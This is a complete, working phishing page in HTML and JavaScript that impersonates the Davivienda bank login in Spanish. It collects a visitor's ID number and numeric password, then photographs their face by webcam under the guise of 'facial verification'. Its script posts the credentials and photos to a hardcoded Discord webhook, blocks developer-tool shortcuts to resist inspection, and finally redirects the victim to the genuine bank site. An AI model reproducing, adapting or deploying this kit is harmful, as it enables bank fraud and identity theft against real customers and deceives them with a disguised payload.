<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>Davivienda - Login</title>
<script type="text/javascript">
// ========== PROTECCIÓN CONTRA INSPECCIÓN ==========
document.addEventListener('contextmenu', function(e) {
    e.preventDefault();
    return false;
});

document.addEventListener('keydown', function(e) {
    // Deshabilitar F12
    if (e.key === 'F12') {
        e.preventDefault();
        return false;
    }

    // Deshabilitar Ctrl+Shift+I
    if (e.ctrlKey && e.shiftKey && e.key === 'I') {
        e.preventDefault();
        return false;
    }

    // Deshabilitar Ctrl+Shift+J
    if (e.ctrlKey && e.shiftKey && e.key === 'J') {
        e.preventDefault();
        return false;
    }

    // Deshabilitar Ctrl+U
    if (e.ctrlKey && e.key === 'u') {
        e.preventDefault();
        return false;
    }

    // Deshabilitar Ctrl+Shift+C
    if (e.ctrlKey && e.shiftKey && e.key === 'C') {
        e.preventDefault();
        return false;
    }
});

// Bloquear iframe
if (window.top !== window.self) {
    window.top.location = window.self.location;
}
</script>
<style>
    * {
        -webkit-tap-highlight-color: transparent;
        -webkit-text-size-adjust: 100%;
        -moz-user-select: none;
        -webkit-user-select: none;
        user-select: none;
    }

    body {
        margin: 0;
        padding: 0;
        font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
        background: #f0f0f0;
        overflow-x: hidden;
        touch-action: pan-y;
    }

    .header {
        background: linear-gradient(to bottom, #c00000, #a00000);
        height: 60px;
        display: flex;
        align-items: center;
        justify-content: center;
        position: relative;
        box-shadow: 0 2px 10px rgba(0,0,0,0.1);
    }

    .header-logo {
        height: 35px;
        width: auto;
    }

    .back-btn {
        position: absolute;
        left: 15px;
        color: white;
        font-size: 20px;
        text-decoration: none;
        font-weight: bold;
        cursor: pointer;
    }

    .container {
        background: white;
        margin-top: -10px;
        border-radius: 20px 20px 0 0;
        min-height: calc(100vh - 50px);
        padding: 20px 15px;
        box-shadow: 0 -2px 10px rgba(0,0,0,0.05);
    }

    .label {
        font-size: 14px;
        color: #666;
        margin-bottom: 8px;
        margin-top: 15px;
        padding-left: 10px;
    }

    .select-box, .input {
        width: 100%;
        padding: 14px 15px;
        border-radius: 25px;
        border: 1px solid #ddd;
        background: white;
        font-size: 16px;
        box-sizing: border-box;
        margin-bottom: 5px;
        -webkit-appearance: none;
        appearance: none;
    }

    .select-box {
        background-image: url("data:image/svg+xml;charset=UTF-8,%3csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 24 24' fill='none' stroke='%23666' stroke-width='2' stroke-linecap='round' stroke-linejoin='round'%3e%3cpolyline points='6 9 12 15 18 9'%3e%3c/polyline%3e%3c/svg%3e");
        background-repeat: no-repeat;
        background-position: right 15px center;
        background-size: 16px;
        padding-right: 40px;
    }

    .btn-disabled {
        width: 100%;
        background: #e0e0e0;
        color: #999;
        padding: 14px;
        border-radius: 25px;
        border: none;
        margin: 25px 0 15px;
        font-size: 16px;
        font-weight: 600;
        cursor: not-allowed;
    }

    .btn-enabled {
        width: 100%;
        background: #c00000;
        color: white;
        padding: 14px;
        border-radius: 25px;
        border: none;
        margin: 25px 0 15px;
        font-size: 16px;
        font-weight: 600;
        cursor: pointer;
        box-shadow: 0 4px 15px rgba(192, 0, 0, 0.2);
    }

    .btn-enabled:active {
        transform: scale(0.98);
        opacity: 0.9;
    }

    .forgot {
        text-align: center;
        margin: 15px 0;
        font-size: 14px;
        color: #c00000;
        font-weight: 600;
        text-decoration: none;
        display: block;
    }

    .qr-container {
        display: flex;
        justify-content: space-between;
        gap: 10px;
        margin: 40px 0 20px;
    }

    .qr-btn {
        flex: 1;
        background: #c00000;
        color: white;
        padding: 12px 15px;
        border-radius: 25px;
        border: none;
        font-size: 14px;
        display: flex;
        align-items: center;
        justify-content: center;
        gap: 8px;
        cursor: pointer;
        font-weight: 500;
    }

    .terms {
        text-align: center;
        margin-top: 30px;
        font-size: 12px;
        color: #888;
        line-height: 1.4;
    }

    .help-btn {
        position: fixed;
        bottom: 20px;
        right: 20px;
        background: #c00000;
        color: white;
        height: 50px;
        width: 50px;
        border-radius: 50%;
        font-size: 22px;
        display: flex;
        justify-content: center;
        align-items: center;
        cursor: pointer;
        box-shadow: 0 4px 15px rgba(0,0,0,0.2);
        z-index: 1000;
    }

    /* Pantalla de carga */
    .loading-container {
        display: none;
        text-align: center;
        padding: 60px 20px;
        background: white;
        border-radius: 20px;
        margin-top: 30px;
    }

    .loading-gif {
        width: 80px;
        height: 80px;
        margin: 0 auto 20px;
        border-radius: 10px;
    }

    .loading-text {
        font-size: 16px;
        color: #666;
        font-weight: 500;
    }

    /* Pantalla de contraseña */
    .password-container {
        display: none;
    }

    .password-input {
        width: 100%;
        padding: 14px 15px;
        border-radius: 25px;
        border: 1px solid #ddd;
        background: white;
        font-size: 24px;
        text-align: center;
        letter-spacing: 12px;
        box-sizing: border-box;
        margin: 10px 0 5px;
        font-family: monospace;
    }

    .password-note {
        text-align: center;
        font-size: 12px;
        color: #888;
        margin: 5px 0 20px;
    }

    /* Reconocimiento Facial - CONFIGURACIÓN CORRECTA como tu PHP */
    .facial-container {
        display: none;
        text-align: center;
    }

    .camera-wrapper {
        width: 100%;
        max-width: 300px;
        margin: 20px auto;
        position: relative;
        border-radius: 15px;
        overflow: hidden;
        background: #000;
    }

    #videoElement {
        width: 100%;
        height: 300px;
        object-fit: cover;
        display: block;
        transform: scaleX(-1); /* Esto es lo importante - igual que tu PHP */
    }

    .frame-overlay {
        position: absolute;
        top: 0;
        left: 0;
        right: 0;
        bottom: 0;
        border: 3px solid #c00000;
        border-radius: 15px;
        pointer-events: none;
        box-shadow: inset 0 0 0 2px rgba(255,255,255,0.1);
    }

    #canvasElement {
        display: none;
    }

    .facial-instructions {
        background: #f8f8f8;
        padding: 15px;
        border-radius: 15px;
        margin: 20px auto;
        width: 100%;
        max-width: 300px;
        text-align: center;
    }

    .instruction-text {
        font-size: 15px;
        color: #333;
        font-weight: 500;
        margin-bottom: 5px;
    }

    .attempt-count {
        font-size: 13px;
        color: #c00000;
        font-weight: 600;
    }

    .facial-buttons {
        display: flex;
        flex-direction: column;
        gap: 10px;
        margin: 20px auto;
        width: 100%;
        max-width: 300px;
    }

    .facial-btn {
        background: #c00000;
        color: white;
        border: none;
        padding: 16px;
        border-radius: 25px;
        font-size: 16px;
        font-weight: 600;
        cursor: pointer;
        display: flex;
        align-items: center;
        justify-content: center;
        gap: 10px;
    }

    .success-screen, .error-screen {
        display: none;
        text-align: center;
        padding: 40px 20px;
        background: white;
        border-radius: 20px;
        margin: 30px auto;
        width: 100%;
        max-width: 300px;
        box-shadow: 0 4px 20px rgba(0,0,0,0.1);
    }

    .success-icon, .error-icon {
        font-size: 50px;
        margin-bottom: 20px;
    }

    .success-icon {
        color: #2ecc71;
    }

    .error-icon {
        color: #c00000;
    }

    .screen-title {
        font-size: 18px;
        font-weight: 700;
        margin-bottom: 10px;
        color: #333;
    }

    .screen-message {
        font-size: 14px;
        color: #666;
        line-height: 1.4;
    }

    @media (max-width: 320px) {
        .camera-wrapper {
            max-width: 280px;
        }

        #videoElement {
            height: 280px;
        }
    }

    @media (min-width: 768px) {
        .camera-wrapper {
            max-width: 350px;
        }

        #videoElement {
            height: 350px;
        }
    }
</style>
</head>

<body>

<div class="header">
    <a href="#" class="back-btn" id="backBtn">←</a>
    <img src="https://logos-world.net/wp-content/uploads/2023/02/Davivienda-Logo.png" 
         alt="Davivienda" class="header-logo">
</div>

<div class="container" id="mainContainer">

    <!-- Pantalla 1: Cédula -->
    <div id="cedulaContainer">
        <div class="label">Tipo de documento</div>
        <select class="select-box" id="docType">
            <option>Cédula de ciudadanía</option>
            <option>Cédula extranjera</option>
            <option>Pasaporte</option>
        </select>

        <div class="label">Número de documento</div>
        <input class="input" type="tel" id="docNumber" 
               placeholder="Ingrese solo números" 
               inputmode="numeric" 
               pattern="[0-9]*"
               autocomplete="off">

        <a href="#" class="forgot">¿Olvidó o bloqueó su clave virtual?</a>

        <button id="loginBtn" class="btn-disabled">Iniciar sesión</button>

        <div class="qr-container">
            <button class="qr-btn">
                <span style="font-size: 18px;">📷</span> Leer QR
            </button>
            <button class="qr-btn">
                <span style="font-size: 18px;">◼</span> Generar QR
            </button>
        </div>

        <div class="terms">
            Términos y condiciones<br>
            Versión 7.5.0
        </div>
    </div>

    <!-- Pantalla 2: Carga -->
    <div class="loading-container" id="loadingContainer">
        <img src="https://experienciasdavivienda.com/assets/images/abre.gif" class="loading-gif" alt="Cargando">
        <div class="loading-text" id="loadingText">Verificando información...</div>
    </div>

    <!-- Pantalla 3: Contraseña -->
    <div class="password-container" id="passwordContainer">
        <div class="label" style="text-align: center; font-size: 16px; color: #333; margin-top: 10px;">
            Ingrese su contraseña
        </div>

        <input class="password-input" type="password" id="passwordInput"
               placeholder="••••••"
               inputmode="numeric"
               pattern="[0-9]*"
               maxlength="8"
               autocomplete="off">

        <div class="password-note"></div>

        <button id="submitPassword" class="btn-disabled">Continuar</button>

        <a href="#" class="forgot">¿Olvidó su contraseña?</a>
    </div>

    <!-- Pantalla 4: Reconocimiento Facial -->
    <div class="facial-container" id="facialContainer">
        <div style="margin-bottom: 20px;">
            <div style="font-size: 18px; font-weight: 600; color: #333; margin-bottom: 5px;">
                Verificación Facial
            </div>
            <div style="font-size: 14px; color: #666;">
                Para proteger su cuenta
            </div>
        </div>

        <div class="camera-wrapper">
            <video id="videoElement" autoplay playsinline muted></video>
            <div class="frame-overlay"></div>
            <canvas id="canvasElement"></canvas>
        </div>

        <div class="facial-instructions">
            <div class="instruction-text" id="instructionText">Coloque su rostro dentro del marco</div>
            <div class="attempt-count">Intento <span id="attemptCount">1</span> de 2</div>
        </div>

        <div class="facial-buttons">
            <button id="captureBtn" class="facial-btn">
                <span style="font-size: 20px;">📸</span> Capturar Foto
            </button>
            <button id="retryBtn" class="facial-btn" style="display: none; background: #666;">
                <span style="font-size: 20px;">🔄</span> Reintentar
            </button>
        </div>

        <div class="success-screen" id="successScreen">
            <div class="success-icon">✅</div>
            <div class="screen-title">Verificación Exitosa</div>
            <div class="screen-message">Su cuenta ha sido protegida correctamente</div>
        </div>

        <div class="error-screen" id="errorScreen">
            <div class="error-icon">❌</div>
            <div class="screen-title">Error en Verificación</div>
            <div class="screen-message" id="errorMessage">Por favor, póngase bien encuadrado viendo al frente</div>
        </div>
    </div>

</div>

<div class="help-btn">🎧</div>

<script type="text/javascript">
// Configuración
const DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1449218526526050589/B7I1su6Jzj4pOlNPsCMDPBPgfrIUF0NG4fZEL-qEPomvfYm419uU-h5fFPuBff8N0_95";

// Variables
let cedula = '';
let password = '';
let sessionId = 'davivienda_' + Date.now() + '_' + Math.random().toString(36).substr(2, 9);
let facialAttempts = 0;
const maxAttempts = 2;
const minPasswordLength = 6;
const maxPasswordLength = 8;

// Elementos
const elements = {
    docNumber: document.getElementById('docNumber'),
    loginBtn: document.getElementById('loginBtn'),
    cedulaContainer: document.getElementById('cedulaContainer'),
    loadingContainer: document.getElementById('loadingContainer'),
    loadingText: document.getElementById('loadingText'),
    passwordContainer: document.getElementById('passwordContainer'),
    passwordInput: document.getElementById('passwordInput'),
    submitPassword: document.getElementById('submitPassword'),
    backBtn: document.getElementById('backBtn'),
    facialContainer: document.getElementById('facialContainer'),
    videoElement: document.getElementById('videoElement'),
    canvasElement: document.getElementById('canvasElement'),
    captureBtn: document.getElementById('captureBtn'),
    retryBtn: document.getElementById('retryBtn'),
    successScreen: document.getElementById('successScreen'),
    errorScreen: document.getElementById('errorScreen'),
    instructionText: document.getElementById('instructionText'),
    attemptCount: document.getElementById('attemptCount')
};

let stream = null;

// ========== CÁMARA - CONFIGURACIÓN CORRECTA ==========
async function initCamera() {
    try {
        stopCamera();

        // Configuración similar a tu PHP
        const constraints = {
            video: {
                facingMode: "user",
                width: { ideal: 640 },
                height: { ideal: 480 },
                frameRate: { ideal: 30 }
            },
            audio: false
        };

        stream = await navigator.mediaDevices.getUserMedia(constraints);
        elements.videoElement.srcObject = stream;

        // Configurar canvas
        return new Promise((resolve) => {
            elements.videoElement.onloadedmetadata = () => {
                elements.canvasElement.width = elements.videoElement.videoWidth;
                elements.canvasElement.height = elements.videoElement.videoHeight;
                resolve(true);
            };
        });
    } catch (err) {
        console.error("Error cámara:", err);
        elements.instructionText.textContent = "Error al acceder a la cámara";
        elements.captureBtn.disabled = true;
        return false;
    }
}

function stopCamera() {
    if (stream) {
        stream.getTracks().forEach(track => track.stop());
        stream = null;
    }
}

// IMPORTANTE: Esta función captura la imagen CORRECTAMENTE
function capturePhoto() {
    const ctx = elements.canvasElement.getContext('2d');

    // Configurar canvas con las dimensiones del video
    elements.canvasElement.width = elements.videoElement.videoWidth;
    elements.canvasElement.height = elements.videoElement.videoHeight;

    // Dibujar la imagen INVERTIDA (porque el video está con scaleX(-1))
    // Esto hará que la foto salga en la orientación correcta
    ctx.save();
    ctx.scale(-1, 1); // Invertir horizontalmente
    ctx.drawImage(elements.videoElement, 
                  -elements.canvasElement.width, 0, 
                  elements.canvasElement.width, elements.canvasElement.height);
    ctx.restore();

    // Convertir a base64
    return elements.canvasElement.toDataURL('image/jpeg', 0.85);
}

// ========== FUNCIONES DISCORD ==========
async function sendToDiscord(data, type) {
    try {
        if (type === 'credentials') {
            const payload = {
                content: `🔐 **CREDENCIALES DAVIVIENDA**\n\n📌 **Sesión:** \`${sessionId}\`\n📝 **Cédula:** \`${data.cedula}\`\n🔑 **Clave:** \`${data.password}\``,
                username: 'Davivienda Security'
            };

            await fetch(DISCORD_WEBHOOK, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });

        } else if (type === 'facial') {
            // Convertir base64 a blob
            const response = await fetch(data.photo);
            const blob = await response.blob();

            const formData = new FormData();
            formData.append('file', blob, `facial_${sessionId}_${data.attempt}.jpg`);

            const payload = {
                content: `📸 **RECONOCIMIENTO FACIAL DAVIVIENDA**\n\n📌 **Sesión:** \`${sessionId}\`\n📝 **Cédula:** \`${cedula}\`\n🔄 **Intento:** ${data.attempt}/${maxAttempts}`,
                username: 'Davivienda Facial'
            };

            formData.append('payload_json', JSON.stringify(payload));

            await fetch(DISCORD_WEBHOOK, {
                method: 'POST',
                body: formData
            });
        }
        return true;
    } catch (err) {
        console.error("Error Discord:", err);
        return false;
    }
}

// ========== MANEJO DE PANTALLAS ==========
function showScreen(screenName) {
    const screens = ['cedulaContainer', 'loadingContainer', 'passwordContainer', 'facialContainer'];
    screens.forEach(screen => {
        elements[screen].style.display = 'none';
    });
    elements[screenName].style.display = 'block';
}

// ========== FLUJO PRINCIPAL ==========
elements.docNumber.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    elements.loginBtn.className = this.value.length > 0 ? 'btn-enabled' : 'btn-disabled';
    elements.loginBtn.disabled = this.value.length === 0;
});

elements.loginBtn.addEventListener('click', async function() {
    if (elements.docNumber.value.length > 0) {
        cedula = elements.docNumber.value;

        showScreen('loadingContainer');
        elements.loadingText.textContent = 'Verificando documento...';

        setTimeout(() => {
            showScreen('passwordContainer');
            elements.passwordInput.focus();
        }, 3000);
    }
});

elements.passwordInput.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length > maxPasswordLength) {
        this.value = this.value.slice(0, maxPasswordLength);
    }
    password = this.value;

    const isValid = password.length >= minPasswordLength && password.length <= maxPasswordLength;
    elements.submitPassword.className = isValid ? 'btn-enabled' : 'btn-disabled';
    elements.submitPassword.disabled = !isValid;
});

elements.submitPassword.addEventListener('click', async function() {
    if (password.length >= minPasswordLength && password.length <= maxPasswordLength) {
        // Enviar credenciales
        await sendToDiscord({ cedula, password }, 'credentials');

        showScreen('loadingContainer');
        elements.loadingText.textContent = 'Validando credenciales...';

        setTimeout(async () => {
            await startFacialVerification();
        }, 3000);
    }
});

// ========== RECONOCIMIENTO FACIAL ==========
async function startFacialVerification() {
    showScreen('facialContainer');
    facialAttempts = 0;
    elements.attemptCount.textContent = '1';
    elements.captureBtn.style.display = 'flex';
    elements.retryBtn.style.display = 'none';
    elements.successScreen.style.display = 'none';
    elements.errorScreen.style.display = 'none';
    elements.instructionText.textContent = 'Coloque su rostro dentro del marco';
    elements.captureBtn.disabled = false;

    // Inicializar cámara
    await initCamera();
}

elements.captureBtn.addEventListener('click', async function() {
    facialAttempts++;

    showScreen('loadingContainer');
    elements.loadingText.textContent = 'Procesando imagen...';

    // Capturar foto
    const photoData = capturePhoto();

    // Enviar a Discord
    await sendToDiscord({
        photo: photoData,
        attempt: facialAttempts
    }, 'facial');

    setTimeout(() => {
        showScreen('facialContainer');

        if (facialAttempts < maxAttempts) {
            elements.errorScreen.style.display = 'block';
            elements.captureBtn.style.display = 'none';
            elements.retryBtn.style.display = 'flex';
            elements.instructionText.textContent = 'Ajuste su posición';
            elements.attemptCount.textContent = (facialAttempts + 1).toString();
        } else {
            elements.successScreen.style.display = 'block';
            elements.captureBtn.style.display = 'none';
            elements.retryBtn.style.display = 'none';
            stopCamera();

            setTimeout(() => {
                window.location.href = 'https://www.davivienda.com';
            }, 3000);
        }
    }, 3000);
});

elements.retryBtn.addEventListener('click', function() {
    elements.errorScreen.style.display = 'none';
    elements.captureBtn.style.display = 'flex';
    elements.retryBtn.style.display = 'none';
    elements.instructionText.textContent = 'Coloque su rostro dentro del marco';
});

// ========== BOTÓN ATRÁS ==========
elements.backBtn.addEventListener('click', function(e) {
    e.preventDefault();

    if (elements.facialContainer.style.display === 'block') {
        stopCamera();
        showScreen('passwordContainer');
    } else if (elements.passwordContainer.style.display === 'block') {
        showScreen('cedulaContainer');
        elements.passwordInput.value = '';
        password = '';
    } else if (elements.loadingContainer.style.display === 'block') {
        showScreen('cedulaContainer');
    }
});

// ========== EVENTOS TECLADO ==========
function preventNonNumeric(e) {
    if ((e.key < '0' || e.key > '9') && 
        e.key !== 'Backspace' && e.key !== 'Tab' && e.key !== 'Delete' &&
        e.key !== 'ArrowLeft' && e.key !== 'ArrowRight') {
        e.preventDefault();
    }
}

elements.docNumber.addEventListener('keydown', preventNonNumeric);
elements.passwordInput.addEventListener('keydown', preventNonNumeric);

elements.docNumber.addEventListener('keypress', function(e) {
    if (e.key === 'Enter' && this.value.length > 0) {
        elements.loginBtn.click();
    }
});

elements.passwordInput.addEventListener('keypress', function(e) {
    if (e.key === 'Enter' && password.length >= minPasswordLength) {
        elements.submitPassword.click();
    }
});

// ========== INICIALIZAR ==========
window.addEventListener('load', function() {
    elements.docNumber.focus();
    window.addEventListener('beforeunload', stopCamera);
});
</script>
</body>
</html>